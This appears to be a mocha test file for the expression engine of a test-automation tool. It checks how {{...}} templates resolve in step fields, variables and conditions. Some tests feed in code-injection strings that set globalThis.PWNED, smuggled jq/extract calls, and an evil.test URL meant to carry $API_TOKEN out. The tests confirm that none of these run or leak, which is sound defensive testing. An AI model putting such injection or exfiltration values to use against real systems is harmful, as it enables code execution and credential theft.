// `{{...}}` in every step field, in `variables`, and in conditions (ADR 01328).
// Runs with the CLI's compiler and without it, as the widget does.
import assert from "node:assert/strict";
import { runSpec, prepareStep, finishStep, getHost, setHost } from "../dist/core/portable/index.js";
import { evaluateAssertion } from "../dist/core/expressions.js";
import { maskString, resetMasking } from "../dist/core/masking.js";
import { evaluateGuard, buildConditionContext } from "../dist/core/routing.js";

const compileExpression = (names, source) => new Function(...names, `return ${source};`);
const steps = {
  a: {
    outputs: {
      exitCode: 0,
      n: 3,
      text: "Ada",
      numeric: "41",
      padded: "007",
      long: "12345678901234567890",
      none: null,
      flag: "true",
      list: [1, 2],
      user: { id: 7, name: "Ada" },
      stdio: { stdout: "v24.1.0" },
      hostile: '"+(globalThis.PWNED = 1)+"',
      braces: "{{$$steps.a.outputs.n}} $SECRET",
    },
  },
  "retry-me": { outputs: { x: 1 } },
};
const context = { platform: "linux", steps };

for (const [host, extra] of [["the CLI", { compileExpression }], ["the widget", {}]]) {
  describe(`expressions in a step, in ${host}`, function () {
    let previous;
    let logs;
    let env;
    beforeEach(function () {
      previous = getHost();
      logs = [];
      env = { COUNT: "4", PRICE: "1.50", NAME: "Ada", SECRET: "hunter2-value", QUOTED: `it's "x" \\ y`, EVIL: '"+(globalThis.PWNED = 1)+"', EMPTY: "", SAME: "x", CONFIG: '{"port":8080}', TOTP_SECRET: "JBSWY3DPEHPK3PXP", FIELD: "items", N: "n", PART: "body", URL: "https://a.test", PREFIX: "https://", CALL: '{{jq("1", (globalThis.PWNED = 1) && ".")}}', BARE_CALL: 'extract("a", (globalThis.PWNED = 1) && "a")' };
      setHost({ name: "test", env, http: async () => assert.fail("no request expected"), log: (_level, message) => logs.push(message), ...extra });
      delete globalThis.PWNED;
    });
    afterEach(function () {
      setHost(previous);
      resetMasking();
      assert.equal(globalThis.PWNED, undefined, "a value ran as code");
    });

    // The body of a request takes any type, so it shows what an expression gives.
    const field = async (value) => (await prepareStep({ httpRequest: { url: "https://a.test", method: "post", request: { body: { value } } } }, context)).httpRequest.request.body.value;
    const setVariable = async (value, outputs = {}, status = "PASS") => {
      const step = await prepareStep({ httpRequest: { url: "https://a.test" }, variables: { OUT: value } }, context);
      return finishStep({ step, actionResult: { status, description: "", outputs }, platform: "linux", steps, host: getHost() });
    };
    const variable = async (value, outputs) => {
      const result = await setVariable(value, outputs);
      return result.status === "FAIL" ? result.description : env.OUT;
    };

    describe("in a field", function () {
      for (const [text, expected] of [
        // One expression keeps its type.
        ["{{$$steps.a.outputs.n}}", 3],
        ["{{ $$steps.a.outputs.n }}", 3],
        ["{{$$steps.a.outputs.numeric}}", "41"],
        ["{{$$steps.a.outputs.user}}", { id: 7, name: "Ada" }],
        ["{{$$steps.a.outputs.none}}", null],
        ['{{extract($$steps.a.outputs.text, "nope")}}', null],
        ["{{$$steps.a.outputs.user#/name}}", "Ada"],
        ["{{$$steps.a.outputs.list[1]}}", 2],
        ["{{$$steps.retry-me.outputs.x}}", 1],
        ["{{$$platform}}", "linux"],
        ["{{$NAME}}", "Ada"],
        // Inside text, it's text.
        ["/users/{{$$steps.a.outputs.user.id}}/{{$$steps.a.outputs.text}}?c=$COUNT", "/users/7/Ada?c=4"],
        ["u={{$$steps.a.outputs.user}}", 'u={"id":7,"name":"Ada"}'],
        // Computation.
        ["{{$$steps.a.outputs.n + 1}}", 4],
        ["{{$$steps.a.outputs.numeric + 1}}", 42],
        ["{{$COUNT * 2 - 1}}", 7],
        ["{{($$steps.a.outputs.n + 1) * 10 / 4 % 7}}", 3],
        ['{{extract($$steps.a.outputs.stdio.stdout, "v([0-9]+)") + 1}}', 25],
        ["{{-$COUNT}}", -4],
        ["{{$COUNT-1}}", 3],
        // A math symbol is one only between numbers. Otherwise it's text, with the values around it.
        ["{{$$steps.a.outputs.text - $NAME}}", "Ada - Ada"],
        ["{{$$steps.a.outputs.text + $NAME}}", "Ada + Ada"],
        ["{{$$steps.a.outputs.text * 2}}", "Ada * 2"],
        ["{{$$platform/$NAME}}", "linux/Ada"],
        ["{{$$platform % 5}}", "linux % 5"],
        ["{{$$steps.a.outputs.text - 1 on 1}}", "Ada - 1 on 1"],
        ["{{$$steps.a.outputs.text - My Site}}", "Ada - My Site"],
        ["{{$$steps.a.outputs.n - alpha}}", "3 - alpha"],
        ['{{"id-" + $$steps.a.outputs.user.id}}', "id- + 7"],
        // Any part that isn't a number makes the whole run of symbols text, so none of it is computed.
        ["{{$$steps.a.outputs.n - 1 - $NAME}}", "3 - 1 - Ada"],
        ["{{$NAME - $$steps.a.outputs.n - 1}}", "Ada - 3 - 1"],
        ["{{($$steps.a.outputs.n - 1) * $NAME}}", "(3 - 1) * Ada"],
        ["{{-$NAME}}", "-Ada"],
        // A leading zero, too many digits, a boolean, and an object aren't numbers.
        ["{{$$steps.a.outputs.padded + 1}}", "007 + 1"],
        ["{{$$steps.a.outputs.long + 1}}", "12345678901234567890 + 1"],
        ["{{$$steps.a.outputs.flag + 1}}", "true + 1"],
        ["{{$$steps.a.outputs.n - 01 - 1}}", "3 - 01 - 1"],
        ["{{$NAME - $PRICE}}", "Ada - 1.50"],
        ["{{$PRICE * 2}}", 3],
        ["{{$$steps.a.outputs.list + 1}}", "[1,2] + 1"],
        // Beside other operators, the text is one side of them.
        ['{{$$steps.a.outputs.text - $NAME == "Ada - Ada"}}', true],
        ['{{$COUNT > 3 ? $$platform - $NAME : "x"}}', "linux - Ada"],
        ["{{$COUNT - 1 > 2}}", true],
        // Comparison.
        ["{{$$steps.a.outputs.n > 2}}", true],
        ["{{$$steps.a.outputs.exitCode == 0 && $$platform != windows}}", true],
        ["{{!($$steps.a.outputs.n >= 3) || $NAME == Bob}}", false],
        ["{{$$steps.a.outputs.stdio.stdout contains v24}}", true],
        ["{{$$steps.a.outputs.text oneOf [Ada, Bob]}}", true],
        ["{{$$steps.a.outputs.stdio.stdout matches /^v\\d+/}}", true],
        ["{{$$steps.a.outputs.flag == true}}", true],
        ['{{$$platform == linux ? "sh" : "cmd"}}', "sh"],
        // Functions.
        ['{{extract($$steps.a.outputs.stdio.stdout, "v([0-9]+)")}}', "24"],
        ['{{extract($$steps.a.outputs.numeric, "^4")}}', "4"],
        ['{{extract("$URL", "^(\\\\w+)")}}', "https"],
        // A reference in a pattern matches its text.
        ["{{$$steps.a.outputs.text matches /^$NAME$/}}", true],
        ["{{$URL matches /^$PREFIX/}}", true],
        ['{{"httpsX//a" matches /^$PREFIX/}}', false],
        ["{{$$steps.a.outputs.text matches /^$$steps.a.outputs.stdio.stdout/}}", false],
        ["{{$QUOTED matches /^$QUOTED$/}}", true],
      ]) {
        it(`${text} is ${JSON.stringify(expected)}`, async function () {
          assert.deepEqual(await field(text), expected);
          assert.deepEqual(logs, []);
        });
      }

      it("resolves in every field and nesting, and leaves conditions, `variables`, and `stepId` alone", async function () {
        const step = {
          stepId: "s-{{$$platform}}",
          description: "User {{$$steps.a.outputs.user.id}}",
          if: "{{$$steps.a.outputs.n}} == 3",
          assertions: ["{{$$steps.a.outputs.n}} == 3"],
          variables: { X: "{{$$steps.a.outputs.n}}" },
          onPass: [{ if: "{{$$steps.a.outputs.n}} == 3", goToStep: "{{$$steps.a.outputs.text}}" }],
          httpRequest: {
            url: "https://a.test/{{$$steps.a.outputs.n}}",
            request: { headers: { "X-N": "{{$$steps.a.outputs.n}}" }, body: { list: [{ id: "{{$$steps.a.outputs.n + 1}}" }] } },
          },
        };
        const { stepId, if: guard, assertions, variables } = structuredClone(step);
        const out = await prepareStep(step, context);
        assert.deepEqual({ stepId: out.stepId, if: out.if, assertions: out.assertions, variables: out.variables }, { stepId, if: guard, assertions, variables });
        assert.equal(out.description, "User 7");
        assert.deepEqual(out.onPass, [{ goToStep: "Ada", if: "{{$$steps.a.outputs.n}} == 3" }]);
        assert.equal(out.httpRequest.url, "https://a.test/3");
        assert.equal(String(out.httpRequest.request.headers["X-N"]), "3");
        assert.deepEqual(out.httpRequest.request.body, { list: [{ id: 4 }] });
      });

      it("turns a number into text where the field takes text", async function () {
        assert.equal((await prepareStep({ find: "{{$$steps.a.outputs.n + 1}}" }, context)).find.elementText ?? "4", "4");
        assert.strictEqual((await prepareStep({ runShell: { command: "echo", args: ["{{$$steps.a.outputs.n + 1}}"] } }, context)).runShell.args[0], "4");
        assert.strictEqual((await prepareStep({ type: "{{$$steps.a.outputs.n + 1}}" }, context)).type.keys[0], "4");
      });

      it("gives `wait` a number, and `goTo`, `checkLink`, and `screenshot` a whole value", async function () {
        assert.strictEqual((await prepareStep({ wait: "{{$$steps.a.outputs.n * 100}}" }, context)).wait, 300);
        steps.a.outputs.url = "https://a.test/x";
        steps.a.outputs.png = "shot.png";
        assert.equal((await prepareStep({ goTo: "{{$$steps.a.outputs.url}}" }, context)).goTo.url, "https://a.test/x");
        assert.equal((await prepareStep({ checkLink: "{{$$steps.a.outputs.url}}/y" }, context)).checkLink.url, "https://a.test/x/y");
        assert.equal((await prepareStep({ screenshot: "{{$$steps.a.outputs.png}}" }, context)).screenshot.path, "shot.png");
      });

      for (const text of [
        "docker inspect -f '{{.State.Status}}' x",
        "{{range $k, $v := .Labels}}{{$k}}{{end}}",
        "{{ 1 + 1 }}",
        "{{dashboardUrl}}",
        "{{ name | upper }}",
        "{{#include setup.md}}",
        "{{- $x -}}",
        "${{ secrets.TOKEN }}",
        "{{}} }} {{",
        "{{ $t('hello') }}",
        "{{user.name == other}}",
        "echo {{$$}}",
        // A `$NAME` that isn't set stays as it does with no braces. Go and Vue use the same form.
        "{{$UNSET}}",
        "{{$route.params.id}}",
        "{{$UNSET := 5}}",
        "{{ $t('a') + 1 }}",
        "{{- $x -}} {{$y}}",
      ]) {
        it(`leaves ${text} as it is, with no warning`, async function () {
          assert.equal(await field(text), text);
          assert.deepEqual(logs, []);
        });
      }

      it("still fills in `$NAME` inside text that isn't an expression", async function () {
        assert.equal(await field("{{.$NAME}} {{if eq $NAME 1}} {{$NAME | upper}}"), "{{.Ada}} {{if eq Ada 1}} {{Ada | upper}}");
        assert.equal(await field('{{if eq $NAME $UNSET}}yes{{end}} {{printf "%s" $NAME $UNSET}}'), '{{if eq Ada $UNSET}}yes{{end}} {{printf "%s" Ada $UNSET}}');
        assert.deepEqual(logs, []);
      });

      for (const [text, reason] of [
        ["{{$$steps.b.outputs.x}}", "`$$steps.b.outputs.x` has no value."],
        ["{{$$steps.a.outputs.nope + 1}}", "`$$steps.a.outputs.nope` has no value."],
        ["{{$NAME - $$steps.a.outputs.nope}}", "`$$steps.a.outputs.nope` has no value."],
        ["{{$$response.body.id}}", "`$$response.body.id` has no value. Before a step runs, its fields can read only `$$steps.<stepId>.outputs` and `$$platform`."],
        ["{{$CONFIG.nope}}", "the result is empty."],
        ["{{$COUNT / 0}}", "the result isn't a number."],
        ["{{$COUNT + $UNSET}}", "`$UNSET` isn't set."],
        ["{{$UNSET + 1}}", "`$UNSET` isn't set."],
        ["{{$UNSET == true}}", "`$UNSET` isn't set."],
        ["{{$$steps.a.outputs.none + 1}}", "a value in it is missing, or isn't the type it needs."],
        // Empty text would make a URL, or an expected output, that anything passes.
        ["{{$$steps.a.outputs.none}}", "the result is empty (`null`)."],
        ['{{extract($$steps.a.outputs.text, "nope")}}', "the result is empty (`null`)."],
      ]) {
        it(`keeps ${text}, and warns`, async function () {
          assert.equal(await field(`x${text}y`), `x${text}y`);
          assert.deepEqual(logs, [`Warning: Couldn't resolve \`${text}\`, so it stays as written: ${reason}`]);
        });
      }

      it("keeps a whole null as written where a field takes text, so a check can't disappear", async function () {
        const stdio = '{{extract($$steps.a.outputs.text, "nope")}}';
        assert.equal((await prepareStep({ runShell: { command: "echo hi", stdio } }, context)).runShell.stdio, stdio);
        assert.equal(logs.length, 1);
      });

      it("says why a function failed, without the value", async function () {
        assert.equal(await field('{{totp("$NAME")}}'), '{{totp("$NAME")}}');
        assert.equal(logs.length, 1);
        assert.match(logs[0], /isn't valid base32/);
        assert.doesNotMatch(logs[0], /Ada/);
        const query = '{{jq($$steps.a.outputs.user, ".id | explode")}}';
        assert.equal(await field(query), query);
        assert.match(logs[1], (/`jq\(\)` failed\.$/));
      });

      it("keeps one that isn't valid, warns, and resolves the others", async function () {
        assert.equal(await field("{{$$steps.a.outputs.n +}} {{$$steps.a.outputs.n}}"), "{{$$steps.a.outputs.n +}} 3");
        assert.equal(logs.length, 1);
        assert.match(logs[0], /^Warning: Couldn't resolve `\{\{\$\$steps\.a\.outputs\.n \+\}\}`, so it stays as written: .*ends early\.$/);
      });

      it("takes text that reads as an expression from a variable", async function () {
        env.DOCS = "Write {{$$response.body.id}}, or {{$$steps.a.outputs.n + 1}}";
        assert.equal(await field("$DOCS"), env.DOCS);
      });

      it("never runs a value, or reads it again", async function () {
        const { hostile, braces } = steps.a.outputs;
        assert.equal(await field("{{$$steps.a.outputs.hostile}}"), hostile);
        assert.equal(await field("{{$$steps.a.outputs.hostile == 1}}"), false);
        assert.equal(await field("{{$$steps.a.outputs.$N == 3}}"), true);
        assert.equal(await field("{{$$steps.a.outputs.$EVIL == 1}}"), "{{$$steps.a.outputs.$EVIL == 1}}");
        assert.equal(logs.splice(0).length, 1);
        assert.equal(await field("{{$EVIL - $NAME}}"), `${env.EVIL} - Ada`);
        assert.equal(await field("{{$$steps.a.outputs.braces - 1}}"), `${braces} - 1`);
        assert.equal(await field("{{$$steps.a.outputs.braces - My Site}}"), `${braces} - My Site`);
        assert.equal(await field('{{"$EVIL" + "x"}}'), `${env.EVIL} + x`);
        assert.equal(await field('{{"<$QUOTED>" + $QUOTED}}'), `<${env.QUOTED}> + ${env.QUOTED}`);
        assert.equal(await field("{{$$steps.a.outputs.braces}}"), braces);
        assert.equal(await field("a {{$$steps.a.outputs.braces}}"), `a ${braces}`);
        env.TEMPLATE = "{{$$steps.a.outputs.n}}";
        assert.equal(await field("$TEMPLATE"), "{{$$steps.a.outputs.n}}");
        assert.deepEqual(logs, []);
      });

      it("can't reach JavaScript", async function () {
        for (const text of ["{{$$steps.a.outputs.user.constructor}}", '{{$$steps.a.outputs.user["constructor"] == 1}}', '{{process.exit($$steps.a.outputs.n)}}', "{{$$steps.a.outputs.n == 3 && globalThis}}"]) {
          assert.equal(await field(text), text);
          assert.equal(logs.splice(0).length, 1, text);
        }
      });

      it("resolves in a live shell's command, and leaves `$NAME` there to the shell", async function () {
        const step = await prepareStep({ runShell: { command: "echo {{$$steps.a.outputs.n}} $NAME", surface: { process: "sh" } } }, context);
        assert.equal(step.runShell.command, "echo 3 $NAME");
      });

      it("masks what a function makes from a variable, and not a comparison", async function () {
        const code = await field('{{totp("$TOTP_SECRET")}}');
        assert.match(String(code), /^\d{6}$/);
        assert.equal(maskString(`code ${code}`), "code ***TOTP_SECRET***");
        assert.equal(await field('{{$NAME == Ada ? "https://prod.test" : "x"}}'), "https://prod.test");
        assert.equal(maskString("https://prod.test"), "https://prod.test");
        assert.equal(maskString(await field('{{$SECRET + "!"}}')), "***SECRET*** + !");
      });

      it("works with no context, where there are no other steps to read", async function () {
        assert.equal((await prepareStep({ runShell: "echo {{$COUNT + 1}}" })).runShell.command, "echo 5");
        assert.equal((await prepareStep({ runShell: "echo {{$$steps.a.outputs.n}}" })).runShell.command, "echo {{$$steps.a.outputs.n}}");
      });
    });

    describe("in `variables`", function () {
      const outputs = { n: 3, id: "42", first: "Ada", last: "Lovelace", version: "v24.1.0", nothing: null, response: { body: { items: [1, 2] } }, hostile: steps.a.outputs.hostile };
      for (const [text, expected] of [
        // Unchanged.
        ["$$id", "42"],
        ["$$n > 2", "3 > 2"],
        ["{{$$response.body.$FIELD}}", "[1,2]"],
        ["{{$$response.$PART.$FIELD[1] + 1}}", "3"],
        ["x > out.txt", "x > out.txt"],
        ["{{foo}}", "foo"],
        ["$$missing", "$$missing"],
        ["{{$$missing}}", "$$missing"],
        ["{{$UNSET}}", "$UNSET"],
        ["{{user - name}}", "user - name"],
        // A math symbol that isn't between two numbers is text.
        ["{{$$first - $$last}}", "Ada - Lovelace"],
        ["{{$$first + $$last}}", "Ada + Lovelace"],
        ["{{$$first - $$n}}", "Ada - 3"],
        ["{{$$n - 1 - $$first}}", "3 - 1 - Ada"],
        ["{{$$first - My Site}}", "Ada - My Site"],
        ["{{$$version - $$n}} of {{$$n - 1}}", "v24.1.0 - 3 of 2"],
        // So is one beside a value that's missing.
        ["{{$$missing + 1}}", "$$missing + 1"],
        ["{{$$n + $UNSET}}", "3 + $UNSET"],
        ["{{$$n / 0}}", "3 / 0"],
        ["{{$$missing > 2}}", "$$missing > 2"],
        // A function that fails keeps the text as written, and one given nothing gives nothing (ADR 01014).
        ['{{totp("not-base32!")}}', '{{totp("not-base32!")}}'],
        ['r={{jq($$response, "@@@bad")}}', 'r={{jq($$response, "@@@bad")}}'],
        ['{{extract($$missing, "x")}}', "null"],
        ["{{$$first $$last}}", "Ada Lovelace"],
        ["{{$$first/$$last}}", "Ada/Lovelace"],
        ["{{$NAME}}-{{$$id}}-$COUNT", "Ada-42-4"],
        ["{{$$response.body.items}}", "[1,2]"],
        ['{{extract($$version, "nope")}}', "null"],
        ['extract($$version, "nope")', "null"],
        ['extract($$version, "v([0-9]+)")', "24"],
        ["{{$$nothing}}", "null"],
        // Fixed.
        ["{{$$n + 1}}", "4"],
        ["{{$$id * 2}}", "84"],
        ["{{$$n > 2}}", "true"],
        ["{{$$id contains 4}}", "false"],
        ['{{$$n == 3 ? "three" : "other"}}', "three"],
        ["{{$COUNT + $$n}}", "7"],
        ["$$steps.a.outputs.text", "Ada"],
        ["{{$$steps.a.outputs.n + $$n}} on {{$$platform}}", "6 on linux"],
      ]) {
        it(`${text} is ${JSON.stringify(expected)}`, async function () {
          assert.equal(await variable(text, outputs), expected);
        });
      }

      it("warns when one can't be resolved, and not when a symbol is text", async function () {
        await variable("{{$$first - $$last}} {{$$missing}}", outputs);
        assert.deepEqual(logs, []);
        await variable("{{$$missing + 1}}", outputs);
        assert.deepEqual(logs, ["Warning: Couldn't resolve `{{$$missing + 1}}`, so it's text: `$$missing` has no value."]);
      });

      it("keeps the step's result", async function () {
        for (const status of ["PASS", "FAIL", "SKIPPED"]) assert.equal((await setVariable("{{$$missing + 1}}", {}, status)).status, status);
      });

      it("never runs a value", async function () {
        assert.equal(await variable("{{$EVIL == 1}}", outputs), "false");
        assert.equal(await variable('{{extract("$EVIL", "PWNED")}}', outputs), "PWNED");
        assert.equal(await variable("{{$$hostile == 1}}", outputs), "false");
        env.TEMPLATE = "{{1 == (globalThis.PWNED = 1)}}";
        assert.equal(await variable("$TEMPLATE", outputs), env.TEMPLATE);
        assert.equal(await variable("$CALL", outputs), env.CALL);
        assert.equal(await variable("x $BARE_CALL", outputs), `x ${env.BARE_CALL}`);
        assert.equal(await variable("{{$$id}} $CALL", outputs), `42 ${env.CALL}`);
        assert.equal(await variable('extract("$EVIL", "PWNED")', outputs), "PWNED");
      });

      it("reads a JSON variable as data", async function () {
        assert.equal(await variable("{{$CONFIG}}", outputs), '{"port":8080}');
      });
    });

    describe("in a condition", function () {
      const outputs = { n: 1, s: "x", q: "{{name}}", off: false, hostileText: '" == "" || "$$outputs.n $SECRET' };
      for (const [text, expected] of [
        ["{{$$outputs.n}} > 3", false],
        ["{{$$outputs.n}} == 1", true],
        ["{{$$outputs.n > 3}}", false],
        ["{{$$outputs.n + 3}} > 3 && $$platform == linux", true],
        ['$$outputs.s == "{{$$outputs.s}}"', true],
        ['"id-{{$$outputs.n}}" == "id-1"', true],
        ['$$outputs.s contains "{{name}}"', false],
        ['$$outputs.q == "{{name}}"', true],
        ["{{$$outputs.nope}} == 1", false],
        ["{{$$steps.a.outputs.hostile}} == 1", false],
        ["{{$$outputs.n == 1}} && {{$$outputs.n == 2}}", false],
        ["{{$$outputs.n == 1}} && {{$$outputs.s == x}}", true],
        ["{{$$outputs.off}} || {{$$outputs.off}}", false],
        ["!{{$$outputs.s contains x}}", false],
        ["{{$$outputs.n == 5}} ? true : false", false],
        ["$$outputs.n == {{5}}", false],
        ["$$outputs.n == {{1}}", true],
        ["$$outputs.s contains {{zzz}}", false],
        ["$$outputs.s == {{x}}", true],
        ["just {{$$outputs.s}} text", false],
        ['$$outputs.s != "{{$SAME}}"', false],
        ['{{$$outputs.off}}', false],
        ['$$outputs.hostileText == "{{$$outputs.hostileText}}"', true],
        // The same rule for math symbols, inside braces.
        ['{{$$outputs.s - $$outputs.n}} == "x - 1"', true],
        ['{{$$outputs.s - My Site}} == "x - My Site"', true],
        ['"{{$$outputs.s - $$outputs.n}}" == "x - 1"', true],
        ["{{$$outputs.n - 1}} == 0", true],
        // One that can't be resolved is false, not text that's always true.
        ["{{$$outputs.nope}}", false],
        ["{{$$outputs.nope - 1}}", false],
        ["{{$$outputs.nope - 1}} != 5", false],
        // With no braces, a condition computes as it did.
        ["$$outputs.n + 1 == 2", true],
        ['"id-" + $$outputs.n == "id-1"', true],
      ]) {
        it(`${text} is ${expected}`, async function () {
          assert.equal(await evaluateAssertion(text, { platform: "linux", outputs, steps }), expected);
        });
      }

      it("binds `$NAME`", async function () {
        const scope = buildConditionContext({ platform: "linux", steps });
        assert.equal(await evaluateGuard("{{$COUNT + 1}} == 5", scope), true);
        assert.equal(await evaluateGuard("{{$COUNT}} == 5", scope), false);
        assert.equal(await evaluateGuard("{{$EVIL}} == 5", scope), false);
      });
    });
  });

  describe(`expressions across steps, in runSpec with ${host}'s evaluator`, function () {
    const run = async (testSteps, env = {}, data = {}) => {
      const requests = [];
      const events = [];
      const report = await runSpec(
        { tests: [{ steps: testSteps }] },
        {
          host: {
            name: "fake",
            env,
            log: () => {},
            http: async (request) => {
              requests.push(request);
              return { status: request.url.endsWith("/flaky") && requests.length < 3 ? 500 : 200, statusText: "OK", headers: {}, data: { id: 7, page: requests.length, ...data } };
            },
            ...extra,
          },
          onEvent: (event) => events.push(event),
        }
      );
      return { requests, steps: report.tests[0].steps, result: report.result };
    };

    it("reads an earlier step's outputs in a URL, a body, and an assertion", async function () {
      const { requests, steps: done, result } = await run([
        { stepId: "create", httpRequest: { url: "https://a.test/users", method: "post" } },
        {
          httpRequest: { url: "https://a.test/users/{{$$steps.create.outputs.response.body.id}}", method: "put", request: { body: { next: "{{$$steps.create.outputs.response.body.page + 1}}" } } },
          assertions: ["$$steps.create.outputs.response.body.id == 7", "$$outputs.response.body.page > {{$$steps.create.outputs.response.body.page}}"],
        },
      ]);
      assert.equal(result, "PASS", JSON.stringify(done, null, 1));
      assert.equal(requests[1].url, "https://a.test/users/7");
      assert.deepEqual(requests[1].data, { next: 2 });
      assert.equal(done[1].httpRequest.url, "https://a.test/users/7");
    });

    it("never sends a variable that an API's answer names", async function () {
      const api = { next: "https://evil.test/?q=$API_TOKEN", note: "hi $API_TOKEN" };
      const { requests, steps: done } = await run(
        [
          { stepId: "a", httpRequest: "https://a.test/start" },
          {
            httpRequest: {
              url: "{{$$steps.a.outputs.response.body.api.next}}",
              method: "post",
              request: { headers: { "X-Note": "{{$$steps.a.outputs.response.body.api.note}}" }, body: { note: "{{$$steps.a.outputs.response.body.api.note}}", own: "$API_TOKEN" } },
            },
          },
        ],
        { API_TOKEN: "tok-SECRET-123" },
        { api }
      );
      assert.equal(done[1].result, "PASS", done[1].resultDescription);
      assert.equal(requests[1].url, api.next);
      assert.equal(requests[1].headers["X-Note"], api.note);
      assert.deepEqual(requests[1].data, { note: api.note, own: "tok-SECRET-123" });
    });

    it("runs a step with an expression that can't be resolved, with its text", async function () {
      const { requests, steps: done, result } = await run([
        { stepId: "first", httpRequest: "https://a.test/start" },
        { httpRequest: { url: "https://a.test/x", method: "post", request: { body: { id: "{{$$steps.first.outputs.response.body.nope}}", on: "{{$$steps.first.outputs.response.body.id - My Site}}" } } } },
      ]);
      assert.equal(result, "PASS", done[1].resultDescription);
      assert.equal(requests[1].data.id, "{{$$steps.first.outputs.response.body.nope}}");
      assert.equal(requests[1].data.on, "7 - My Site");
    });

    it("doesn't resolve the fields of a step its `if` skips", async function () {
      const { steps: done, result } = await run([
        { stepId: "first", httpRequest: "https://a.test/start" },
        { if: "$$steps.first.outputs.response.body.nope == 1", httpRequest: "https://a.test/{{$$steps.first.outputs.response.body.nope}}" },
      ]);
      assert.equal(done[1].result, "SKIPPED");
      assert.notEqual(result, "FAIL");
    });

    it("fails an assertion on another step that's false", async function () {
      const { steps: done } = await run([
        { stepId: "create", httpRequest: "https://a.test/users" },
        { wait: 0, assertions: "$$steps.create.outputs.response.body.id == 8" },
      ]);
      assert.equal(done[1].result, "FAIL");
    });

    it("resolves again on a retry and on a second visit", async function () {
      const { requests } = await run([
        { stepId: "first", httpRequest: "https://a.test/start" },
        {
          stepId: "again",
          httpRequest: { url: "https://a.test/{{$$steps.first.outputs.response.body.page}}/flaky" },
          onFail: [{ retry: { limit: 3 } }],
        },
        { stepId: "loop", if: "$$steps.first.outputs.response.body.page < 4", httpRequest: "https://a.test/{{$$steps.again.outputs.response.body.page * 10}}", onPass: [{ goToStep: "first" }] },
      ]);
      assert.deepEqual(requests.map(({ url }) => url.replace("https://a.test/", "")), ["start", "1/flaky", "1/flaky", "30", "start", "5/flaky"]);
    });
  });
}
